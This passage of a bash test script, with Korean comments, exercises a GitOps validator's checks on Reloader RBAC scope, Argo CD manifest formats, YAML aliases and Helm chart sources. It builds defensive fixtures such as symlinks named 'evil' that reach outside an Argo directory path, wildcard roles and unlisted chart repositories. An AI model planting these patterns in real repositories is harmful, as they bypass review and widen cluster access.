  #   var-expansion(V-A3 a04): args의 $(VAR) — kubelet이 펼친 뒤 --namespaces가 합쳐진다
  run_case rel-scoped-var-expansion "$FIX/rel-scoped/var-expansion" 1 \
    "${REL_ARGS_FAIL}[${REL_OK_ARGS},\"\$(RELOADER_EXTRA)\"](4개)" \
    "+${REL_HINT}'\$(' 든 인자 [\"\$(RELOADER_EXTRA)\"]: kubelet 환경 변수 치환" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.3' '-[FAIL] 10.4' "-${REL_HINT}'=' 없는 플래그" "-${REL_HINT}같은 플래그"
  #   args-order: 값·개수는 같고 순서만 다르다 — 목록 정확 일치라 FAIL(단서 없음)
  run_case rel-scoped-args-order "$FIX/rel-scoped/args-order" 1 \
    "${REL_ARGS_FAIL}[\"--namespaces=identity,jt-dev,jt-prod,reloader\",\"--log-level=info\",\"--reload-strategy=annotations\"](3개)" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.3' '-[FAIL] 10.4' "-${REL_HINT}"
  #   decoy-container(V-A6 d05): containers[0]에 기대 args를 가진 미끼 → 10.2는 통과, REL-image 위치 판정만 잡는다
  run_case rel-scoped-decoy-container "$FIX/rel-scoped/decoy-container" 1 \
    "+[FAIL] 10.4 REL-image — $REL_L: Reloader 이미지 컨테이너가 'Deployment/reloader/reloader spec.template.spec.containers.1'에 있다" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.2' '-[FAIL] 10.3' '-[FAIL] 10.4 REL-rbac' '-이미지 저장소' '-command 있음' '-Reloader 이미지(…/stakater/reloader) 컨테이너'
  #   image-registry(V-A6): 다른 레지스트리의 같은 이미지 → REL-image 저장소 판정만 잡는다
  run_case rel-scoped-image-registry "$FIX/rel-scoped/image-registry" 1 \
    "+[FAIL] 10.4 REL-image — $REL_L Deployment/reloader/reloader spec.template.spec.containers.0: 이미지 저장소 'docker.io/stakater/reloader' ≠ ghcr.io/stakater/reloader" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.2' '-[FAIL] 10.3' '-[FAIL] 10.4 REL-rbac' '-컨테이너가 ' '-command 있음' '-Reloader 이미지(…/stakater/reloader) 컨테이너'
  #   rb-subject(V-A4 b03): jt-prod RoleBinding 주체가 다른 SA → REL-rbac-bind만
  run_case rel-scoped-rb-subject "$FIX/rel-scoped/rb-subject" 1 \
    "+[FAIL] 10.4 REL-rbac-bind — $REL_L RoleBinding/jt-prod/reloader-role-binding: subjects [{\"kind\":\"ServiceAccount\",\"name\":\"default\",\"namespace\":\"cloudflared\"}] ≠ [{\"kind\":\"ServiceAccount\",\"name\":\"reloader\",\"namespace\":\"reloader\"}]" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.2' '-[FAIL] 10.3' '-[FAIL] 10.4 REL-rbac-ns' '-[FAIL] 10.4 REL-rbac-rules' '-[FAIL] 10.4 REL-image' '-roleRef'
  #   role-wildcard(V-A5 b05): jt-prod reloader-role에 */*/* 규칙 → REL-rbac-rules 두 줄(와일드카드 · 다수 규칙과 다름)
  run_case rel-scoped-role-wildcard "$FIX/rel-scoped/role-wildcard" 1 \
    "+[FAIL] 10.4 REL-rbac-rules — $REL_L Role/jt-prod/reloader-role: apiGroups·resources·verbs에 와일드카드 [\"*\"]" \
    "+[FAIL] 10.4 REL-rbac-rules — $REL_L Role/jt-prod/reloader-role: rules ≠ 다수 규칙(3/4장" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.2' '-[FAIL] 10.3' '-[FAIL] 10.4 REL-rbac-ns' '-[FAIL] 10.4 REL-rbac-bind' '-[FAIL] 10.4 REL-image' \
    "-[FAIL] 10.4 REL-rbac-rules — $REL_L Role/identity/"
  #   extra-kind(V-A4): 표 밖 kind(ConfigMap) → REL-kinds만
  run_case rel-scoped-extra-kind "$FIX/rel-scoped/extra-kind" 1 \
    "+[FAIL] 10.3 REL-kinds — $REL_L: kind별 개수 불일치 [ConfigMap 1≠0] — 실제 {ConfigMap 1 · Deployment 1 · Role 5 · RoleBinding 5 · ServiceAccount 1}(합계 13)" \
    '-[PASS] 10 REL' '-[FAIL] 10.0' '-[FAIL] 10.1' '-[FAIL] 10.2' '-[FAIL] 10.4'
else
  for c in $REL_PURE; do
    run_case "rel-scoped-$c" "$FIX/rel-scoped/$c" 1 '+[SKIP] 10 REL — 도구 없음(kustomize)'
  done
fi

# --- 검사 11: 형식별 정책(T047 · 계약 §validate.yml 4 「(T047) 형식별 정책」) ---------------------------------------------
# 모든 트리가 부분 트리다 — exit 1은 5.x 등 무관한 FAIL로도 나므로 판정 근거가 아니다. 근거는 하위 코드의 `+[FAIL]` 단언과
# `-[PASS] <코드>` 음성 단언이다. "통과해야 하는 것"(경계)은 fmt/pass 한 트리에 모아 11.1–11.4의 PASS 줄(개수 포함)을 단언한다.
# 렌더에서만 보이는 결함(패치가 더한 items · List가 풀린 ApplicationSet)의 단언은 kustomize가 있을 때만 건다.
fmt_list_r=(); fmt_appset_r=()
if command -v kustomize >/dev/null 2>&1; then
  fmt_list_r=("+[FAIL] 11.1 FMT-list — platform/cloudflared (rendered) 문서 #1 kind 'ConfigMap': 목록 객체 금지(최상위 items 목록")
  fmt_appset_r=("+[FAIL] 11.2 FMT-appset — platform/argocd (rendered) 문서 #1 ApplicationSet/rendered-apps(apiVersion 'argoproj.io/v1alpha1'): ApplicationSet 금지")
fi
#   list: directory source 경로 안의 `kind: List`로 감싼 Application(11.4도 함께 건다) · ConfigMapList + items · items 없는 `kind: List` ·
#     (보강) kind와 무관한 최상위 items 목록 — 파일(ConfigMap)과, 원본은 멀쩡하고 패치가 렌더에서만 더한 것 ·
#     (A1 · 2026-09-30 G4 리뷰) YAML 별칭 `items: *seq` — 파일 쪽 ConfigMap과, directory source 경로의 platform-monitoring(리뷰어의 재현 그대로 —
#     2 · 7.1 · 7.4를 모두 만족하므로 그 검사들의 FAIL 줄이 없고 11.1 · 11.4만 건다) · 병합 키의 우선순위(명시한 items: null 뒤의 병합이 이긴다 —
#     yq의 병합 기본값이 Argo의 디코더와 같다는 것을 고정한다)
run_case fmt-list "$FIX/fmt/list" 1 \
  "+[FAIL] 11.1 FMT-list — clusters/oci-k3s/apps/wrapped-list.yaml 문서 #1 kind 'List': 목록 객체 금지(kind: List — items 유무와 무관)" \
  "+[FAIL] 11.1 FMT-list — misc/configmaplist.yaml 문서 #1 kind 'ConfigMapList': 목록 객체 금지(<Kind>List + 최상위 items 목록)" \
  "+[FAIL] 11.1 FMT-list — misc/list-no-items.yaml 문서 #1 kind 'List': 목록 객체 금지(kind: List — items 유무와 무관)" \
  "+[FAIL] 11.1 FMT-list — misc/items-carrier.yaml 문서 #1 kind 'ConfigMap': 목록 객체 금지(최상위 items 목록" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/wrapped-list.yaml 문서 #1 kind 'List'" \
  "+[FAIL] 11.1 FMT-list — misc/alias-carrier.yaml 문서 #1 kind 'ConfigMap': 목록 객체 금지(최상위 items 목록" \
  "+[FAIL] 11.1 FMT-list — clusters/oci-k3s/apps/platform-monitoring.yaml 문서 #1 kind 'Application': 목록 객체 금지(최상위 items 목록" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/platform-monitoring.yaml 문서 #1 Application/platform-monitoring: 최상위 items 목록 금지(보강)" \
  "+[FAIL] 11.1 FMT-list — misc/merge-order-carrier.yaml 문서 #1 kind 'ConfigMap': 목록 객체 금지(최상위 items 목록" \
  '-clusters/oci-k3s/apps/platform-monitoring.yaml Application/platform-monitoring' '-[FAIL] 11.0' \
  "${fmt_list_r[@]}" '-[FAIL] 11.1 FMT-list — platform/cloudflared/carrier.yaml' '-[PASS] 11.1 FMT-list' '-[FAIL] 11.2' '-[FAIL] 11.3'
#   appset: 파일의 ApplicationSet · 렌더에만 나타나는 ApplicationSet(파일은 ApplicationSetList — 그 목록 객체는 11.1이 건다)
run_case fmt-appset "$FIX/fmt/appset" 1 \
  "+[FAIL] 11.2 FMT-appset — misc/appset.yaml 문서 #1 ApplicationSet/generated-apps(apiVersion 'argoproj.io/v1alpha1'): ApplicationSet 금지" \
  "+[FAIL] 11.1 FMT-list — platform/argocd/appset-list.yaml 문서 #1 kind 'ApplicationSetList'" \
  "${fmt_appset_r[@]}" '-[FAIL] 11.2 FMT-appset — platform/argocd/appset-list.yaml' '-[PASS] 11.2 FMT-appset'
#   dirsource: directory source 경로의 .json · .jsonnet · .libsonnet · 하위 디렉터리 + 위치를 판정할 수 없는 source.path(절대 · 저장소 밖)
run_case fmt-dirsource "$FIX/fmt/dirsource" 1 \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/platform-apps.yaml Application/platform-vault: spec.source.path '/srv/platform/vault' — 절대 경로 금지" \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/platform-apps.yaml Application/platform-dragonfly: spec.source.path '../outside/platform/dragonfly' — 저장소 밖으로 나가는 경로" \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/extra.json: directory source 경로 clusters/oci-k3s/apps(kustomization 없음 — Argo가 디렉터리째 읽는다)에 .json 파일 금지" \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/extra.jsonnet: directory source 경로 clusters/oci-k3s/apps(kustomization 없음 — Argo가 디렉터리째 읽는다)에 .jsonnet 파일 금지" \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/lib.libsonnet: directory source 경로 clusters/oci-k3s/apps(kustomization 없음 — Argo가 디렉터리째 읽는다)에 .libsonnet 파일 금지" \
  "+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/nested/: directory source 경로 clusters/oci-k3s/apps의 하위 디렉터리 금지" \
  '-[PASS] 11.3 FMT-dirsource' '-[FAIL] 11.1' '-[FAIL] 11.2' '-[FAIL] 11.4'
#   dirsource-kind: Role · 둘째 문서의 ClusterRoleBinding(첫 문서 Application은 걸리지 않는다) · apiVersion이 다른 Application ·
#     kind 없는 문서 · (보강) 최상위 items 목록을 가진 Application. kustomization이 있는 경로(platform/)는 보지 않는다 ·
#     (A1 후속) 병합 키(`<<: *m`)로 들인 items 목록 — has()는 병합으로 들어온 키를 보지 못했다 ·
#     별칭으로 적은 kind(`kind: *k`)의 multi-source Application — 11.4는 풀어서 Application으로 받아들이고, 같은 파일을 보는 7.4가 풀어서 건다
#     (11.4만 풀면 `select(.kind == "Application")`이 별칭을 보지 못하는 2 · 7.x를 이 문서가 통째로 지난다 — 회귀를 막는 단언)
run_case fmt-dirsource-kind "$FIX/fmt/dirsource-kind" 1 \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/role.yaml 문서 #1 kind 'Role'(apiVersion 'rbac.authorization.k8s.io/v1'): directory source 경로에는 Application(argoproj.io/…)만" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/app-then-crb.yaml 문서 #2 kind 'ClusterRoleBinding'(apiVersion 'rbac.authorization.k8s.io/v1')" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/not-argo-app.yaml 문서 #1 kind 'Application'(apiVersion 'example.com/v1')" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/no-kind.yaml 문서 #1: kind 없음" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/items-app.yaml 문서 #1 Application/platform-dragonfly: 최상위 items 목록 금지(보강)" \
  "+[FAIL] 11.1 FMT-list — clusters/oci-k3s/apps/items-app.yaml 문서 #1 kind 'Application': 목록 객체 금지(최상위 items 목록" \
  "+[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/merge-items-app.yaml 문서 #1 Application/platform-kafka: 최상위 items 목록 금지(보강)" \
  "+[FAIL] 11.1 FMT-list — clusters/oci-k3s/apps/merge-items-app.yaml 문서 #1 kind 'Application': 목록 객체 금지(최상위 items 목록" \
  "+[FAIL] 7.4 APP-source-multi — clusters/oci-k3s/apps/alias-kind-app.yaml Application/platform-openfga: spec.sources(multi-source) 금지" \
  '-[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/alias-kind-app.yaml' '-[FAIL] 11.0' \
  '-[FAIL] 11.4 FMT-dirsource-kind — clusters/oci-k3s/apps/app-then-crb.yaml 문서 #1' '-[FAIL] 11.4 FMT-dirsource-kind — platform/' \
  '-[PASS] 11.4 FMT-dirsource-kind' '-[FAIL] 11.3'
#   pass(경계): README.md · kustomization 경로의 .json·Role · 트리에 없는 경로 · 빈 문서가 섞인 Application 파일 ·
#     items 없는 <Kind>List · items가 맵인 <Kind>List · argoproj.io가 아닌 ApplicationSet — 11.x의 FAIL이 하나도 없어야 한다
run_case fmt-pass "$FIX/fmt/pass" 1 \
  '+[PASS] 11.1 FMT-list — 목록 객체(kind: List · 최상위 items 목록) 없음' \
  '+[PASS] 11.2 FMT-appset — ApplicationSet(argoproj.io/…) 없음' \
  '+[PASS] 11.3 FMT-dirsource — directory source 경로 1개(clusters/oci-k3s/apps) — .json·.jsonnet·.libsonnet 파일·하위 디렉터리 없음 · Application source.path 3개 = directory source 1 · kustomization 1 · 트리에 없음 1' \
  '+[PASS] 11.4 FMT-dirsource-kind — directory source 경로 1개의 YAML 파일 1개 · 문서 2개 모두 Application(argoproj.io/…) · 빈 문서 2개 건너뜀' \
  '+[PASS] 11.5 FMT-symlink — 심볼릭 링크 0개 — 작업 트리 항목 ' \
  '-[FAIL] 11.'
#   alias-unresolvable(11.0 fail-closed): 맵이 아닌 값(문자열 앵커)을 가리키는 병합 키 — 파싱은 되지만 explode(.)가 멈춘다. 풀지 못한 문서는
#     목록 객체인지 판정할 수 없어 11.0이 걸고 11.1 PASS 줄이 없다. 같은 문서를 풀어 읽는 다른 식도 조용히 건너뛰지 않는다(fail-closed) —
#     misc/의 파일은 2 · 7.1(YQ_APP) · 7.4(YQ_APP_SRC) · 11.3(YQ_APP_PATHS)의 "yq 추출 실패", platform/kafka의 kustomization은 7.3 ⓐ(YQ_KUST_BASES)와
#     12.1(YQ_HELM_SCAN), platform/dragonfly의 generators:가 부르는 파일은 12.3(YQ_LEGACY_GEN). 이 줄들은 식마다 explode(.)가 있다는 것도 짚는다
#     (풀지 않는 식은 이 문서들을 오류 없이 읽고 지나간다 — 2026-09-30 G4 수정 전 실측)
run_case fmt-alias-unresolvable "$FIX/fmt/alias-unresolvable" 1 \
  '+[FAIL] 11.0 FMT-alias — misc/unresolvable-merge.yaml: yq로 문서를 풀어 읽지 못했다' \
  '+[FAIL] 11.0 FMT-alias — platform/kafka/kustomization.yaml: yq로 문서를 풀어 읽지 못했다' \
  '+[FAIL] 2 APP-SSA — yq 추출 실패: misc/unresolvable-merge.yaml' \
  '+[FAIL] 7.1 WAVE — yq 추출 실패: misc/unresolvable-merge.yaml' \
  '+[FAIL] 7.4 APP-source — yq 추출 실패: misc/unresolvable-merge.yaml' \
  '+[FAIL] 11.3 FMT-dirsource — yq 추출 실패: misc/unresolvable-merge.yaml' \
  '+[FAIL] 7.3 WAVE-secrets-base — platform/kafka/kustomization.yaml: base 항목(resources·bases·components)을 yq로 풀어 읽지 못했다' \
  '+[FAIL] 12.1 HELM-repo — platform/kafka/kustomization.yaml: yq로 읽지 못했다 — 차트 출처를 판정할 수 없다' \
  "+[FAIL] 12.3 HELM-legacy — platform/dragonfly/kustomization.yaml: generators·transformers 항목 'unresolvable-gen.yaml'(→ platform/dragonfly/unresolvable-gen.yaml)를 yq로 풀어 읽지 못했다" \
  '-[PASS] 11.1 FMT-list' '-[FAIL] 11.1' '-[FAIL] 11.4'

# --- 검사 11.3 · 11.4 · 심볼릭 링크(A2 · 계약 형식별 정책 「심볼릭 링크」 행 — 그중 directory source 경로 바로 아래) — 임시 트리(tests/.tmp) ---------
# 링크는 커밋되는 픽스처로 두지 않는다(체크아웃 설정 core.symlinks에 따라 일반 파일로 풀릴 수 있다). 원본 fixtures/fmt/link/를 tests/.tmp/로 복사하고
# directory source 경로(clusters/oci-k3s/apps)에 링크 셋 — 파일(→ 열거 밖 payload/evil-app.txt의 Application: 다른 리비전 · kustomize 패치) ·
# 디렉터리(→ payload/) · 대상 없음 — 을 만든다. 11.3이 셋 다 "심볼릭 링크 금지"로 걸고(디렉터리 링크를 "하위 디렉터리"로 읽지 않는다), 11.4는 링크를
# 따라가지 않으므로 일반 파일 1개만 본다(PASS 줄의 개수로 짚는다). 같은 링크를 트리 어디든의 판정(11.5)도 건다 — 코드가 달라 두 줄씩 나온다
# (트리 어디든의 링크 케이스는 아래 「검사 11.5」 — 임시 git 저장소 도우미 tg 뒤에 둔다). Git Bash는 MSYS=winsymlinks:nativestrict일 때만 진짜 링크를 만든다(아니면 조용히
# 복사한다) — 만든 뒤 [[ -L ]]로 확인하고, 링크를 만들 수 없는 환경(권한 없는 Windows 등)에서는 준비 실패가 아니라 이유를 적은 [SKIP]이다(건너뜀으로
# 센다). CI · 판정용 실행(CI=true · VALIDATE_TESTS_REQUIRE_TOOLS=1)에서는 SKIP하지 않고 실패한다 — 러너(Linux)는 링크를 만든다.
FL_ROOT="$TMP/fmt-dirsource-link"
FL_WHY=''
fl_tree() { # → 0 준비됨 · 1 준비 실패 · 2 링크를 만들 수 없는 환경(FL_WHY에 이유)
  local a="$FL_ROOT/clusters/oci-k3s/apps" l
  mkdir -p "$FL_ROOT" || return 1
  cp -R "$FIX/fmt/link/." "$FL_ROOT/" || return 1
  if ! ( cd "$a" && export MSYS="${MSYS:+$MSYS }winsymlinks:nativestrict" \
         && ln -s ../../../payload/evil-app.txt evil.yaml && ln -s ../../../payload linked-dir \
         && ln -s ../../../payload/missing.yaml broken.yaml ); then
    FL_WHY='ln -s 실패(Windows는 개발자 모드나 관리자 권한이 있어야 진짜 링크를 만든다)'; return 2
  fi
  for l in evil.yaml linked-dir broken.yaml; do
    [[ -L "$a/$l" ]] || { FL_WHY="ln -s가 링크가 아닌 것을 만들었다($l)"; return 2; }
  done
}
if any_selected fmt-dirsource-link; then
  mkdir -p "$TMP"
  fl_rc=0; fl_tree 2>>"$TMP/fmt-link.log" || fl_rc=$?
  FL='+[FAIL] 11.3 FMT-dirsource — clusters/oci-k3s/apps/'
  FL_MSG=': directory source 경로 clusters/oci-k3s/apps의 심볼릭 링크 금지'
  if [[ $fl_rc == 0 ]]; then
    run_case fmt-dirsource-link "$FL_ROOT" 1 \
      "${FL}evil.yaml${FL_MSG}" "${FL}linked-dir${FL_MSG}" "${FL}broken.yaml${FL_MSG}" \
      '-하위 디렉터리 금지' '-[PASS] 11.3 FMT-dirsource' \
      "+[FAIL] 11.5 FMT-symlink — clusters/oci-k3s/apps/evil.yaml: 심볼릭 링크 금지(→ '../../../payload/evil-app.txt')" \
      "+[FAIL] 11.5 FMT-symlink — clusters/oci-k3s/apps/linked-dir: 심볼릭 링크 금지(→ '../../../payload')" \
      "+[FAIL] 11.5 FMT-symlink — clusters/oci-k3s/apps/broken.yaml: 심볼릭 링크 금지(→ '../../../payload/missing.yaml' · 대상 없음)" \
      '-[PASS] 11.5 FMT-symlink' \
      '+[PASS] 11.4 FMT-dirsource-kind — directory source 경로 1개의 YAML 파일 1개 · 문서 1개 모두 Application(argoproj.io/…) · 빈 문서 0개 건너뜀' \
      '-[FAIL] 11.4' '-[FAIL] 11.1' '-[FAIL] 11.0'
  elif [[ $fl_rc == 2 && ${VALIDATE_TESTS_REQUIRE_TOOLS:-0} != 1 && ${CI:-} != true ]]; then
    NSKIP=$((NSKIP + 1))
    printf '[SKIP] fmt-dirsource-link — 이 환경에서 심볼릭 링크를 만들 수 없다: %s — 11.3(링크 금지) · 11.4(링크를 따라가지 않음)는 이번 실행에서 확인되지 않았다(CI 러너는 돌린다)\n' "$FL_WHY"
  else
    fail_case fmt-dirsource-link "임시 트리를 만들 수 없음 — ${FL_WHY:-$(tr -d '\r' < "$TMP/fmt-link.log" | tail -n 3 | tr '\n' ' ')}"
  fi
else
  skip_cases fmt-dirsource-link
fi

# --- 검사 12: 차트 출처(T047 · 계약 §validate.yml 4 「(T047) 차트 저장소 허용 목록」·「charts/」·「--enable-helm」) ---------------
# 12.1–12.3은 kustomization **파일**을 검사 1보다 먼저 읽는다 — 걸린 kustomization(과 그것을 base로 끌어오는 kustomization)은 검사 1이
# 렌더하지 않으므로 아래 네 트리는 helm·네트워크 없이 돈다(허용하지 않은 저장소에서 차트를 받아 오지 않는다). 렌더를 건너뛴 줄(1 KUST)은
# 검사 1이 도는 경우(kustomize 있음)에만 찍히므로 그 단언은 kustomize가 있을 때만 건다.
HS_SKIP='kustomize build 건너뜀: '
hs_repo_k=(); hs_version_k=(); hs_legacy_k=(); hs_block_k=()
if command -v kustomize >/dev/null 2>&1; then
  hs_repo_k=("+[FAIL] 1 KUST — ${HS_SKIP}platform/cert-manager — 차트 출처 판정(12.1)에 걸렸다" '-kustomize build 실패: platform/cert-manager')
  hs_version_k=("+[FAIL] 1 KUST — ${HS_SKIP}platform/external-secrets — 차트 출처 판정(12.2)에 걸렸다"
    "+[FAIL] 1 KUST — ${HS_SKIP}platform/vault — 차트 출처 판정(12.2)에 걸렸다")
  hs_legacy_k=("+[FAIL] 1 KUST — ${HS_SKIP}platform/vault — 차트 출처 판정(12.3)에 걸렸다"
    "+[FAIL] 1 KUST — ${HS_SKIP}platform/cert-manager — 차트 출처 판정(12.3)에 걸렸다"
    "+[FAIL] 1 KUST — ${HS_SKIP}platform/external-secrets — 차트 출처 판정(12.3)에 걸렸다")
  hs_block_k=("+[FAIL] 1 KUST — ${HS_SKIP}platform/cert-manager — 차트 출처 판정(base tests/vendored-base)에 걸렸다")
fi
#   repo: #1 목록 밖 저장소 · #2 이름은 맞고 저장소가 다름 · #3 저장소는 맞고 이름이 다름 · #4 끝의 '/' · #5 repo 없음 · #6 name 없음 ·
#     #7 허용 쌍(걸리지 않는다). bootstrap/argocd가 없는 부분 트리라 12.4는 대상 없음이다
HR='platform/cert-manager/kustomization.yaml helmCharts'
run_case helm-src-repo "$FIX/helm-src/repo" 1 \
  "+[FAIL] 12.1 HELM-repo — $HR #1 'mystery-chart': repo 'https://charts.example.invalid' — (이름, 저장소) 쌍이 허용 목록에 없다" \
  "+[FAIL] 12.1 HELM-repo — $HR #2 'cert-manager': repo 'https://charts.jetstack.io' ≠ 허용 목록의 'oci://quay.io/jetstack/charts'" \
  "+[FAIL] 12.1 HELM-repo — $HR #3 'cert-manager-csi-driver': repo 'oci://quay.io/jetstack/charts' — (이름, 저장소) 쌍이 허용 목록에 없다" \
  "+[FAIL] 12.1 HELM-repo — $HR #4 'cert-manager': repo 'oci://quay.io/jetstack/charts/' ≠ 허용 목록의 'oci://quay.io/jetstack/charts'" \
  "+[FAIL] 12.1 HELM-repo — $HR #5 'cert-manager': repo 없음" \
  "+[FAIL] 12.1 HELM-repo — $HR #6: name 없음" \
  '+[PASS] 12.4 HELM-argocd — bootstrap/argocd 없음 — 부분 트리(픽스처)라 대상 없음(helmCharts를 쓰는 kustomization 1개)' \
  "-$HR #7" '-[PASS] 12.1 HELM-repo' '-[FAIL] 12.2' '-[FAIL] 12.3' "${hs_repo_k[@]}"
#   version: version 없음 · 빈 문자열(둘 다 허용 쌍 — 12.1은 걸리지 않는다)
run_case helm-src-version "$FIX/helm-src/version" 1 \
  "+[FAIL] 12.2 HELM-version — platform/external-secrets/kustomization.yaml helmCharts #1 'external-secrets': version 없음" \
  "+[FAIL] 12.2 HELM-version — platform/vault/kustomization.yaml helmCharts #1 'vault': version이 빈 값" \
  '+[PASS] 12.1 HELM-repo' '-[PASS] 12.2 HELM-version' '-[FAIL] 12.1' '-[FAIL] 12.3' "${hs_version_k[@]}"
#   legacy: 최상위 helmGlobals · 최상위 helmChartInflationGenerator · generators:가 부르는 kind: HelmChartInflationGenerator 파일
#     (그 kustomization의 helmCharts는 허용 쌍이지만 --enable-helm 빌드가 레거시 생성기를 돌리므로 렌더하지 않는다) ·
#     (A3 · 2026-09-30 G4 리뷰) 같은 생성기를 `kind: List`로 감싼 파일 — 최상위 kind만 보던 판정은 지나갔다
run_case helm-src-legacy "$FIX/helm-src/legacy" 1 \
  "+[FAIL] 12.3 HELM-legacy — platform/vault/kustomization.yaml: 최상위 키 'helmGlobals' 금지" \
  "+[FAIL] 12.3 HELM-legacy — platform/cert-manager/kustomization.yaml: 최상위 키 'helmChartInflationGenerator' 금지" \
  "+[FAIL] 12.3 HELM-legacy — platform/external-secrets/kustomization.yaml: generators·transformers 항목 'legacy-inflator.yaml'(→ platform/external-secrets/legacy-inflator.yaml)가 kind: HelmChartInflationGenerator" \
  "+[FAIL] 12.3 HELM-legacy — platform/external-secrets/kustomization.yaml: generators·transformers 항목 'wrapped-inflator.yaml'(→ platform/external-secrets/wrapped-inflator.yaml)가 kind: HelmChartInflationGenerator" \
  "+[FAIL] 12.3 HELM-legacy — platform/external-secrets/legacy-inflator.yaml 문서 #1 kind 'HelmChartInflationGenerator': 레거시 생성기 설정 금지" \
  '+[PASS] 12.1 HELM-repo' '+[PASS] 12.2 HELM-version' '-[PASS] 12.3 HELM-legacy' "${hs_legacy_k[@]}"
#   block(보강): 허용 쌍만 쓰는 kustomization이 파일 열거 밖(--root의 tests/)의 kustomization을 base로 끌어오고, 그 base가 목록 밖 저장소를
#     쓴다 — 12.1은 base로 끌려온 kustomization까지 보고, 끌어온 쪽도 렌더하지 않는다(--enable-helm 빌드가 base의 차트까지 받는다) ·
#     (A1 후속) platform/vault가 resources 항목을 YAML 별칭으로 적어 tests/vendored-alias를 끌어온다 — kustomize는 별칭을 풀어 빌드하는데,
#     문자열 태그 항목만 따라가던 사전 판정은 건너뛰었다(허용 목록 밖 차트를 검사 1이 받으러 갔다)
if command -v kustomize >/dev/null 2>&1; then
  hs_block_k+=("+[FAIL] 1 KUST — ${HS_SKIP}platform/vault — 차트 출처 판정(base tests/vendored-alias)에 걸렸다" '-kustomize build 실패: platform/vault')
fi
run_case helm-src-block "$FIX/helm-src/block" 1 \
  "+[FAIL] 12.1 HELM-repo — tests/vendored-base/kustomization.yaml helmCharts #1 'mystery-chart': repo 'https://charts.example.invalid' — (이름, 저장소) 쌍이 허용 목록에 없다" \
  "+[FAIL] 12.1 HELM-repo — tests/vendored-alias/kustomization.yaml helmCharts #1 'alias-chart': repo 'https://charts.example.invalid' — (이름, 저장소) 쌍이 허용 목록에 없다" \
  '-[FAIL] 12.1 HELM-repo — platform/cert-manager' '-[FAIL] 12.1 HELM-repo — platform/vault' '-[PASS] 12.1 HELM-repo' "${hs_block_k[@]}"

# --- 검사 12.4 · 12.5 · 임시 트리(tests/.tmp) ----------------------------------------------------------------------------------
# .gitignore의 앵커 없는 `charts/` 때문에 이름이 charts인 디렉터리 아래의 파일은 커밋되는 픽스처로 만들 수 없다. 트리의 나머지는
# tests/fixtures/helm-src/tree/ 에 두고, 실행 중에 tests/.tmp/<케이스>/ 로 복사한 뒤 argocd-cm 변형(helm-src/argocd-cm/<변형>.yaml)과
# charts/ 아래를 여기서 만든다(준비 실패는 fail_case — 검사 6 SHA 경로의 임시 저장소와 같다).
# helmCharts 인플레이트는 네트워크를 쓰지 않는다: kustomize는 <kustomization>/charts/<name>-<version>/<name>/ 에 차트가 이미 있으면 받지 않고
# 그것을 쓴다(kustomize v5.8.1 chartExistsLocally) — 그 자리에 작은 차트(ConfigMap 1장)를 둔다. 트리의 version(0.0.1-local)은 실재하지 않으므로
# 로컬 차트가 없으면 받기가 실패한다(조용히 인터넷의 차트를 쓰지 않는다). 로컬 차트 렌더에는 helm이 필요하다.
HS_ES_VER='0.0.1-local'   # tests/fixtures/helm-src/tree/platform/external-secrets/kustomization.yaml 의 version과 같아야 한다
HS_ROOT=''
hs_local_chart() { # <트리> <kustomization 디렉터리(트리 기준)> <차트 이름> <version> — 인플레이트 캐시 자리에 작은 차트를 둔다
  local c="$1/$2/charts/$3-$4/$3"
  mkdir -p "$c/templates" || return 1
  printf 'apiVersion: v2\nname: %s\nversion: %s\n' "$3" "$4" > "$c/Chart.yaml" || return 1
  : > "$c/values.yaml" || return 1
  printf 'apiVersion: v1\nkind: ConfigMap\nmetadata:\n  name: %s-local-chart\n' "$3" > "$c/templates/configmap.yaml"
}
hs_tree() { # <케이스> <argocd-cm 변형> — helm-src/tree 복사 + argocd-cm 변형 + 로컬 차트 → 전역 HS_ROOT (if 조건 안 — 단계마다 확인)
  HS_ROOT="$TMP/$1"
  mkdir -p "$HS_ROOT" || return 1
  cp -R "$FIX/helm-src/tree/." "$HS_ROOT/" || return 1
  cp "$FIX/helm-src/argocd-cm/$2.yaml" "$HS_ROOT/bootstrap/argocd/argocd-cm.yaml" || return 1
  hs_local_chart "$HS_ROOT" platform/external-secrets external-secrets "$HS_ES_VER"
}
hs_tree_chartsdir() { # 12.5 — hs_tree(ok) + 캐시 자리 밖의 charts 둘 + 캐시 안의 하위 차트 자리(세지 않아야 한다)
  hs_tree helm-src-chartsdir ok || return 1
  mkdir -p "$HS_ROOT/platform/external-secrets/charts/external-secrets-$HS_ES_VER/external-secrets/charts" || return 1
  mkdir -p "$HS_ROOT/apps/charts/overlays/dev" || return 1
  printf 'apiVersion: kustomize.config.k8s.io/v1beta1\nkind: Kustomization\nresources: []\n' \
    > "$HS_ROOT/apps/charts/overlays/dev/kustomization.yaml" || return 1
  mkdir -p "$HS_ROOT/platform/cloudflared/charts" || return 1
